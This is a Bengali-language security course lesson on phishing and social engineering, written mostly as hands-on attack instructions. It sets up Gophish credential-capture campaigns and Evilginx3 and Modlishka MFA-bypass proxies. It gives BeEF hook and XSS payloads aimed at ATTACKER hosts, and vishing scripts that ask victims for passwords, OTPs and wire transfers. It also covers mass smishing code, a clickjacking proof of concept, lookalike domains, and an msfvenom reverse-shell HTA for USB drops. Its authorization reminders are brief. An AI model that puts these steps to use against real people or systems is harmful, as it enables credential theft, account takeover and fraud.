# ক্লাস ২৪: Phishing & Social Engineering — Gophish, Evilginx, BeEF, Vishing 🎣

> **লেভেল:** Advanced | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** ক্লাস ২৩ (OSINT)

---

## 🎯 এই ক্লাসে যা শিখব

- Phishing attack methodology
- Gophish — phishing campaign management
- Evilginx3 — 2FA bypass phishing
- HiddenEye / SocialFish — credential harvesting
- BeEF (Browser Exploitation Framework)
- Spear phishing ও whaling
- Vishing (voice phishing)
- Smishing (SMS phishing)
- ClickJacking attacks

---

## 🧠 Social Engineering Psychology

```
Core Principles (Robert Cialdini):
1. Authority    – CEO বলেছে → comply করো
2. Urgency      – "এখনই করো! System breach হচ্ছে!"
3. Social Proof – "সবাই করেছে, তুমিও করো"
4. Reciprocity  – "আমি সাহায্য করলাম, তুমিও করো"
5. Liking       – Familiar/friendly person
6. Scarcity     – "Last chance!"

Attack Types:
- Phishing:      Mass email attack
- Spear Phishing: Targeted, personalized email
- Whaling:       CEO/CFO/Board targeted
- Vishing:       Voice call
- Smishing:      SMS
- Pretexting:    Fake identity/scenario
- Baiting:       USB drop, free download
- Quid Pro Quo:  Fake IT support
```

---

## 📧 Gophish — Phishing Campaign

```bash
# Gophish: Complete phishing campaign management
# - Templates, landing pages, SMTP, tracking

# ══════════════════════════════════════
# SETUP
# ══════════════════════════════════════
# Download: github.com/gophish/gophish/releases
wget https://github.com/gophish/gophish/releases/latest/download/gophish-linux-64bit.zip
unzip gophish-linux-64bit.zip && cd gophish
sudo ./gophish

# Admin panel: https://127.0.0.1:3333
# Default login: admin/gophish → change immediately!
# Public phishing: http://0.0.0.0:80

# ══════════════════════════════════════
# SETUP COMPONENTS IN ORDER
# ══════════════════════════════════════

# 1. EMAIL TEMPLATE
# Create realistic phishing email:
# Subject: "Action Required: Password Expiry Notice"
# Body HTML:
"""
<html><body>
<p>Dear {{.FirstName}},</p>
<p>Your IT team has detected that your password expires in 24 hours.</p>
<p>Please click below to update immediately:</p>
<a href="{{.URL}}">Update Password Now</a>
<p>IT Security Team</p>
</body></html>
"""
# {{.FirstName}} = Gophish variable from target list
# {{.URL}} = your phishing URL with tracking token

# 2. LANDING PAGE
# Clone real login page:
# Gophish → Landing Pages → Import Site
# URL: https://accounts.target.com/login
# Gophish clones it automatically!
# Enable: "Capture Submitted Data"
# Enable: "Capture Passwords"
# Redirect to: https://accounts.target.com/login (after submit)

# 3. SENDING PROFILE (SMTP)
# Use SendGrid/Mailgun/Amazon SES (paid)
# Or: postfix + relaxed SPF
# Host: smtp.sendgrid.net:587
# Username: apikey
# Password: YOUR_SENDGRID_API_KEY

# 4. USERS & GROUPS
# Import CSV:
# First Name, Last Name, Email, Position
# John, Smith, j.smith@target.com, Engineering Manager

# 5. CAMPAIGN
# Name + Template + Landing Page + URL + SMTP + Target Group
# Start Campaign → Watch results!

# ══════════════════════════════════════
# RESULTS ANALYSIS
# ══════════════════════════════════════
# Dashboard shows:
# - Emails sent
# - Emails opened (tracking pixel)
# - Links clicked
# - Credentials submitted
# - Reports (user flagged email)

# Export CSV for full timeline
```

---

## 🎭 Evilginx3 — 2FA Bypass Phishing

```bash
# Evilginx: Reverse proxy phishing → bypass MFA!
# Victim enters real creds on real site through your proxy
# You capture session cookies = authenticated access!

# ══════════════════════════════════════
# SETUP
# ══════════════════════════════════════
# Need: VPS + domain + DNS
# Evilginx3: github.com/kgretzky/evilginx2

# Install:
git clone https://github.com/kgretzky/evilginx3
cd evilginx3 && make
sudo ./evilginx3 -developer  # dev mode (no real DNS needed)

# Configure:
config domain phish.evil.com
config ipv4 YOUR_VPS_IP

# ══════════════════════════════════════
# PHISHLETS
# ══════════════════════════════════════
# Phishlets = pre-built proxy configs for popular sites

# List phishlets:
phishlets

# Enable phishlet (example: GitHub):
phishlets hostname github phish.evil.com
phishlets enable github

# Create lure (phishing URL):
lures create github
lures edit 0 redirect_url https://github.com
lures get-url 0
# → https://phish.evil.com/xxxx (your phishing URL!)

# ══════════════════════════════════════
# MONITORING SESSION
# ══════════════════════════════════════
sessions       # list sessions
sessions 0     # view session 0

# Session shows:
# - Username/password captured
# - Session token (cookies)
# - Remote IP

# Use captured cookies in browser!

# ══════════════════════════════════════
# CUSTOM PHISHLET (YAML)
# ══════════════════════════════════════
# Create custom phishlet for any site:
# phishlets/customsite.yaml:
name: 'customsite'
proxy_hosts:
  - {phish_sub: '', orig_sub: 'www', domain: 'target.com', session: true, is_landing: true}
auth_tokens:
  - domain: '.target.com'
    keys: ['session', 'token']
credentials:
  username: {key: 'username', search: '(.*)', type: 'post'}
  password: {key: 'password', search: '(.*)', type: 'post'}
```

---

## 🪤 Credential Harvesters

```bash
# ══════════════════════════════════════
# SETOOLKIT (Social Engineering Toolkit)
# ══════════════════════════════════════
sudo setoolkit

# Menu:
# 1) Social-Engineering Attacks
# → 2) Website Attack Vectors
# → 3) Credential Harvester Attack Method
# → 2) Site Cloner
# URL to clone: https://accounts.google.com
# Your IP: (your server)

# Access: http://YOUR_IP → cloned page!
# Captured credentials shown in terminal

# ══════════════════════════════════════
# HIDDEN EYE
# ══════════════════════════════════════
git clone https://github.com/DarkSecDevelopers/HiddenEye-Legacy
cd HiddenEye-Legacy && pip3 install -r requirements.txt
python3 HiddenEye.py

# Built-in templates:
# Google, Facebook, Instagram, Twitter, GitHub, etc.
# Advanced mode: OTP bypass, redirect

# ══════════════════════════════════════
# MODLISHKA
# ══════════════════════════════════════
# Another 2FA bypass proxy (like Evilginx)
go get github.com/drk1wi/Modlishka
./Modlishka -t google.com -phishing yourdomain.com
```

---

## 🌐 BeEF — Browser Exploitation Framework

```bash
# BeEF: Hook browsers → run JS attacks
# Once hooked: keylog, screenshot, steal cookies, redirect

# ══════════════════════════════════════
# SETUP
# ══════════════════════════════════════
sudo apt install beef-xss -y
# Start:
cd /usr/share/beef-xss && sudo beef

# Access: http://127.0.0.1:3000/ui/panel
# Default: beef/beef

# Beef hook URL (insert in victim page):
<script src="http://ATTACKER:3000/hook.js"></script>

# Or via XSS:
# Find stored XSS → inject hook.js script tag

# ══════════════════════════════════════
# COMMANDS AFTER HOOK
# ══════════════════════════════════════
# Browser → Hooked Browsers → select victim

# Network:
# - Get Internal Network (IP scan)
# - Port Scanner
# - Ping Sweep

# Browser:
# - Get Cookie
# - Get Browser History
# - Get Clipboard (Chrome extension needed)
# - Take Screenshot (via getUserMedia)
# - Webcam Snapshot (request permission)

# Social Engineering:
# - Fake Flash Update (download malware)
# - Fake Google reCAPTCHA
# - Pretty Theft (fake credential popup)

# Exploitation:
# - Browser autopwn (Metasploit integration!)
# - Java exploit
# - Firefox extensions attacks

# ══════════════════════════════════════
# BEEF + XSS INTEGRATION
# ══════════════════════════════════════
# If you have XSS on target site:
# Payload to inject:
<script>document.location="http://ATTACKER:3000/hook.js"</script>
# Or less obvious:
var s=document.createElement('script');s.src='//ATTACKER/hook.js';document.head.appendChild(s)
```

---

## 📞 Vishing (Voice Phishing)

```bash
# Vishing: Phone call social engineering
# Goal: Extract credentials, codes, info

# ══════════════════════════════════════
# SCENARIOS
# ══════════════════════════════════════
# Scenario 1: IT Help Desk
# "Hi, this is Mike from IT Security.
#  We've detected suspicious login from Russia.
#  I need to verify your identity. What's your employee ID?
#  And can you confirm your current password so I can lock it?"

# Scenario 2: Bank fraud
# "Your account shows suspicious activity.
#  I'm calling from fraud prevention.
#  Please confirm the OTP we just sent to verify."

# Scenario 3: CEO fraud (VP calling)
# "Hi this is [CFO name]. I need you to handle an urgent wire transfer.
#  Don't discuss this with anyone — it's confidential M&A activity."

# ══════════════════════════════════════
# SPOOFING TOOLS
# ══════════════════════════════════════
# SpoofCard: Commercial caller ID spoofing
# VoIP/VOIP services: Twilio, Nexmo

# Local (Asterisk VoIP):
sudo apt install asterisk -y
# Configure /etc/asterisk/sip.conf
# Set CallerID to any number you want

# ══════════════════════════════════════
# PRETEXTING SCENARIOS
# ══════════════════════════════════════
# Research employee names from LinkedIn
# Find CEO name, IT department head name
# Call HR → "Hi, I'm [known IT name], I need..."
# Call IT → "Hi, [CEO name] asked me to call..."
```

---

## 📱 Smishing (SMS Phishing)

```bash
# SMS phishing: Trusted carrier → link drops

# ══════════════════════════════════════
# SMISHING PATTERNS
# ══════════════════════════════════════
# "Your HSBC account has been suspended.
#  Verify: http://hsbc-secure.evil.com"

# "Your parcel cound not be delivered.
#  Pay $1.85 fee: http://fedex-fee.evil.com"

# "You have a tax refund of $523.
#  Claim at: http://irs-refund.evil.com"

# ══════════════════════════════════════
# SMS SENDING
# ══════════════════════════════════════
# Twilio API (mass SMS):
import twilio.rest
client = twilio.rest.Client(ACCOUNT_SID, AUTH_TOKEN)
client.messages.create(
    body="Your account is suspended. Verify: http://evil.com/verify",
    from_="+1234567890",   # your Twilio number
    to="+8801234567890"    # target
)

# For red team: get authorization first!
# Short URL services: bitly, is.gd
# Track clicks!

# ══════════════════════════════════════
# QR CODE PHISHING (Quishing)
# ══════════════════════════════════════
# QR codes bypass email filters!
# Generate QR for phishing URL:
python3 -c "import qrcode; qrcode.make('http://evil.com/phish').save('invoice.png')"
# Embed in email as "scan to pay invoice"
```

---

## 🪆 ClickJacking

```bash
# ClickJacking: Invisible iframe over real button
# Victim thinks clicking "Download" but really clicking "Transfer Money"

# Basic ClickJacking PoC:
cat > clickjack.html << 'EOF'
<html>
<head>
<style>
iframe {
    width: 1000px;
    height: 700px;
    position: absolute;
    top: 0; left: 0;
    opacity: 0.0001;  /* nearly invisible */
    z-index: 10;
}
button {
    position: absolute;
    top: 300px; left: 200px;
    z-index: 5;
}
</style>
</head>
<body>
<button>Click here!</button>
<iframe src="https://target.com/account/transfer?amount=1000&to=attacker"></iframe>
</body>
</html>
EOF

# If target allows framing (no X-Frame-Options)
# → ClickJacking possible!

# Test:
curl -I https://target.com | grep -i "x-frame-options\|content-security-policy"
# If missing → vulnerable!

# ETA auto-detect:
git clone https://github.com/hakluke/hakcheckurl
# Or just test manually in browser with above PoC
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Domain selection for phishing
# Evil domain tricks:
# target.com → target-security.com
# target.com → target.com.evil.com
# target.com → targеt.com (Cyrillic е!)
# target.com → 0target.com

# Register with NameSilo/Namecheap
# Add: SSL certificate (Let's Encrypt free!)
# → HTTPS phishing link = more trust

# Tip 2: Phishing email from same domain
# SPF/DKIM bypass:
# Register: targetsecurity.com (similar)
# Set up proper SPF/DKIM → passes email filters!
# MXToolbox: mxtoolbox.com/EmailHeaders.aspx

# Tip 3: Evilginx on VPS
# Use 2+ subdomains:
# support.target-help.com → more convincing
# Use Cloudflare to hide real IP

# Tip 4: Social media as vector
# LinkedIn InMail → "great company review"
# "Technical assessment" link (actually phishing)

# Tip 5: Physical USB drop
# Leave USB drives in parking lot
# Label: "Q4 2024 Salary Review.xlsx"
# Contains: LNK file → executes payload
# PoC:
# msfvenom -p windows/x64/meterpreter/reverse_tcp \
#   LHOST=ATTACKER LPORT=4444 -f HTA-PSH -o Salary_Review.hta

# Tip 6: Always get written authorization!
# Social engineering without consent = CRIME
```

---

## ✅ চেকলিস্ট

- [ ] Gophish সেটআপ করে দাঁড়ানো করেছি
- [ ] Email template + landing page ক্লোন করেছি
- [ ] Campaign চালিয়ে open rate ও click rate দেখেছি
- [ ] Evilginx3 সেটআপ করে phishlet তৈরি করেছি
- [ ] BeEF দিয়ে browser হুক করেছি
- [ ] Vishing scenario practice করেছি (authorized)
- [ ] ClickJacking PoC বানিয়েছি
- [ ] শুধু অনুমোদিত engagement-এ ব্যবহার করেছি
